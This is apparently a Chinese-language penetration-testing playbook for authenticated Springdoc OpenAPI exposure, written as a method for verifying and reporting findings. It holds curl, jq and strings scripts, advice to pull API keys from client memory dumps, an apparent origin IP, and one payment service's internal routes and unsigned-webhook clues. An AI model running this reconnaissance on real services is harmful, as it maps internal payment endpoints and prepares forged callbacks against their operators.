# Springdoc OpenAPI / Swagger UI 生产暴露（认证后过度暴露）—— 内部路由与支付回调契约测绘

## 0. 模式与价值

Spring Boot 3 + springdoc-openapi 默认把下面这些路径注册成**公开 handler**：

```
/v3/api-docs                     /v3/api-docs.yaml
/v3/api-docs/swagger-config      /swagger-ui/index.html
/swagger-ui.html (302 → /swagger-ui/index.html)
/swagger-ui/swagger-ui.css       /swagger-ui/swagger-initializer.js
```

如果网关只在统一入口加了「API Key + Bearer」前置门、而没对文档路径单独 deny/降权，那么**任意已注册普通用户**都能拿到完整 OpenAPI。这类暴露的价值不在于「能不能直接打」，而在于：

1. 把后续越权/伪造回调的黑盒猜路径，变成「照文档逐条打」；
2. 用「OpenAPI paths − 客户端静态产物字面量」做差集，能精确定位**客户端根本不调用的内部接口**；
3. 回调 schema 里的 `required: false` 直接告诉你哪些签名头服务端不强制。

## 1. 前置条件

- 一组能过网关的凭据。典型组合：`X-API-Key`（App 内置常量，从客户端内存 dump / 流量抓取取得）+ 任意自助注册用户的 `Authorization: Bearer <JWT>`。
- 完全匿名打不到时**不要直接放弃**：本类型的常态就是「认证后过度暴露」，匿名 401 反而证明端点存在。
- 出口：`curl --noproxy '*'`；有源站 IP 时用 `--resolve` 直连复测，排除 CDN 缓存/改写。

## 2. 探测：路径字典 + 四态门禁

```bash
T=https://<api-host>; K='<X-API-Key>'; J='<Bearer JWT>'

# 2.1 路径字典（逐条 -o /dev/null 记 code+size，别只看 200）
for p in /app/api/v3/api-docs /app/api/v3/api-docs.yaml /app/api/v3/api-docs/swagger-config \
         /app/api/swagger-ui/index.html /app/api/swagger-ui.html \
         /app/api/swagger-ui/swagger-ui.css /app/api/swagger-ui/swagger-initializer.js \
         /app/api/v2/api-docs /app/api/swagger-resources; do
  printf '%-55s ' "$p"
  curl -s --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
    -H "X-API-Key: $K" -H "Authorization: $J" "$T$p"
done

# 2.2 四态门禁（判定「暴露」还是「端点不存在」的关键）
req(){ curl -s --noproxy '*' -o /tmp/b -w "$1 -> %{http_code} %{size_download}\n" "$@" ; }
curl -s --noproxy '*' -o /tmp/b -w 'no-cred      -> %{http_code} %{size_download}  ' "$T/app/api/v3/api-docs"; head -c 200 /tmp/b; echo
curl -s --noproxy '*' -o /tmp/b -w 'key-only     -> %{http_code} %{size_download}  ' -H "X-API-Key: $K" "$T/app/api/v3/api-docs"; head -c 200 /tmp/b; echo
curl -s --noproxy '*' -o /tmp/b -w 'bearer-only  -> %{http_code} %{size_download}  ' -H "Authorization: $J" "$T/app/api/v3/api-docs"; head -c 200 /tmp/b; echo
curl -s --noproxy '*' -o api-docs.json -w 'key+bearer   -> %{http_code} %{size_download}\n' \
  -H "X-API-Key: $K" -H "Authorization: $J" "$T/app/api/v3/api-docs"
```

实测四态（同一端点，2026-11-10）：

| 组合 | 回显 | 含义 |
|---|---|---|
| 无凭证 | `401 / 174` `{"error":"Unauthorized","message":"Access token is required. Please include 'Authorization: Bearer <token>' header"}` | token 门在前 |
| 只 `X-API-Key` | `401 / 174` 同上 | 仍卡 token 门 |
| 只 `Bearer` | `403 / 92` `{"error":"Forbidden","message":"API key is required","status":403}` | 换了个门失败 |
| key + Bearer | **`200 / 147374`** 完整 OpenAPI | 命中 |

> 判据：**401/174 与 403/92 是两套不同错误体 = 两个独立前置门**。只带其一时不要误判成「端点不存在 / 已下线」。两个都带还 401，才回去查凭据是否失效。

免凭证绕过变体（本例 5 种全失败，别浪费时间）：尾斜杠 `/v3/api-docs/`、大小写 `/V3/api-docs`、`/API-DOCS`、双斜杠 `//v3/api-docs`、路径折叠 `/app//api/v3/api-docs`。

## 3. 解析：全量路由与「客户端不可见」差集（本条最值钱的一步）

```bash
# 3.1 路由清单
jq -r '.paths | keys[]' api-docs.json | sort > paths_server.txt
jq -r '.info, (.paths|length), (.components.schemas|length)' api-docs.json

# 3.2 客户端静态产物里的路径字面量（Flutter 取 libapp.so，Android 取 dex/classes*.dex，均可先 strings）
strings -a libapp.so classes*.dex assets/**/* 2>/dev/null \
  | grep -oE '/(v[0-9]+/)?[a-z0-9][a-z0-9_/-]{2,80}' | sort -u > paths_client.txt

# 3.3 差集 = 客户端永不调用、服务端真实存在的内部接口
comm -23 paths_server.txt paths_client.txt > paths_internal_only.txt
wc -l paths_server.txt paths_client.txt paths_internal_only.txt
grep -Ei 'create-order|checkout|topup|points|referral|webhook|callback|attest|admin|internal' paths_internal_only.txt
```

本例：服务端 103 条，其中 **54 条在客户端静态产物里零引用**，覆盖

- 整条 eSIM 下单链：`/v1/esim/create-order`、`/v1/esim/topup/create-order`、`.../checkout`
- 积分抵现：`/v1/points/price`（参数 `serviceName` + `referenceId` + `amount`）
- 推荐奖励：`/v1/referrals/{claim,validate,leaderboard}`
- 支付回调：`/v1/payments/webhook/{stripe,paystack}`
- 服务端信任写入点：`/v1/integrity/ios/attest`（接受 CBOR attestation object 并存公钥）

> 定性判据：差集非空 **且** 差集中出现 create-order / checkout / points / referrals / webhook 这类语义 ⇒ 是「内部面暴露」。
> 反例（不要报）：差集为空、或差集只剩前端 UI 的 GET 列表接口 ⇒ 只是文档把前端接口抄了一遍，属纯配置噪音。

## 4. 提取支付回调契约（对本类目标最直接的杠杆）

```bash
jq -r '.paths | keys[] | select(test("webhook|callback|notify|ipn";"i"))' api-docs.json
jq '.paths["/v1/payments/webhook/stripe"]' api-docs.json
jq '.paths["/v1/payments/webhook/paystack"]' api-docs.json
```

本例回显要点：

- header 参数名精确给出：`Stripe-Signature`、`X-Paystack-Signature`
- 两者均标注 **`required: false`**，请求体 schema 为裸 `string`
- 交付物写法：给出「精确 header 名 + 签名头非必填」这一线索，说明可为伪造回调的定向验证；**是否真能伪造是本条之外的独立 finding，不要在这里下结论。**

## 5. 源站复核（排除 CDN 层伪造/缓存）

```bash
curl -s --noproxy '*' --resolve <api-host>:443:<ORIGIN_IP> \
  -H "X-API-Key: $K" -H "Authorization: $J" \
  "https://<api-host>/app/api/v3/api-docs" -o api-docs-origin.json
python3 - <<'PY'
import json
a=json.load(open('api-docs.json'))['paths']; b=json.load(open('api-docs-origin.json'))['paths']
print(len(a), len(b), 'paths equal:', set(a)==set(b))
PY
```

本例源站（`49.12.147.190`）与 Cloudflare 边缘返回均为 `200 / 147374`，103 条路径逐条一致（`paths equal: True`）⇒ 应用自身暴露，不是边缘层产物。

## 6. 失败原因 / 边界

1. **401/174 vs 403/92 混判**：这是两套门。只带一种必然失败，别当成端点不存在。
2. **匿名 404 或 SPA 大页面 200**：说明 springdoc 未注册或被网关拦掉；此路不通，转去 `/v2/api-docs`、`/doc.html`（knife4j）、`/swagger-resources` 或网关影子路由。
3. **`/swagger-ui.html` 返回 302**：springdoc 的正常重定向（→ `/swagger-ui/index.html`），不是不存在；跟着 `Location` 走。
4. **只看到 `/swagger-ui/index.html` 200 就下结论**：必须再验证 `swagger-config` 指向的 `configUrl` 真的能取到 JSON，否则可能只是一个静态壳。
5. **Documented-but-not-real**：OpenAPI 里有路由 ≠ 网关真的转发。挑 2–3 条做实际请求（400/422 业务校验错误即代表已进 handler），再写进报告。
6. **文档里 `securitySchemes=null` / global `security=null` / DTO 无凭据字段**：此时定性必须收敛为「路由与契约泄露」，不要写成「凭据泄露」（本例 48 个 DTO 全查过，无 apiKey/secret/password）。
7. **key/JWT 会随构建轮换**：脚本里一律用占位符，不要写死。
8. **走代理导致假阴性**：`000`/TLS EOF/代理错误页优先怀疑代理，先 `--noproxy '*'` 重试。

## 7. 报告口径（三件套）

不要只写「Swagger UI 可访问」。按下面三件套写，才说明得了风险：

1. **差集条数**：OpenAPI paths 总数 vs 客户端产物零引用数（本例 103 / 54）；
2. **业务域**：差集命中的具体链路（下单、收银台、积分、推荐、回调、attest）；
3. **回调契约**：webhook 路径 + 精确签名 header 名 + `required` 值 + 请求体类型。

## 8. 复现清单（照着做）

```
[ ] 拿 X-API-Key（客户端内存/流量）+ 任意注册用户 JWT
[ ] 打 /v3/api-docs 四态，确认 200 且 body 以 {"openapi":"3. 开头
[ ] 拉 .yaml 与 swagger-ui/index.html + swagger-config，确认 UI 真可用
[ ] jq 出 paths 总数、筛 webhook/callback，读 parameters.required
[ ] strings 客户端产物 → 差集 → 按语义筛内部写路由
[ ] --resolve 源站复测，paths 逐条比对
[ ] 抽 2–3 条内部路由实打一次，确认网关确实转发（400/422 业务校验即算）
[ ] 报告写三件套
```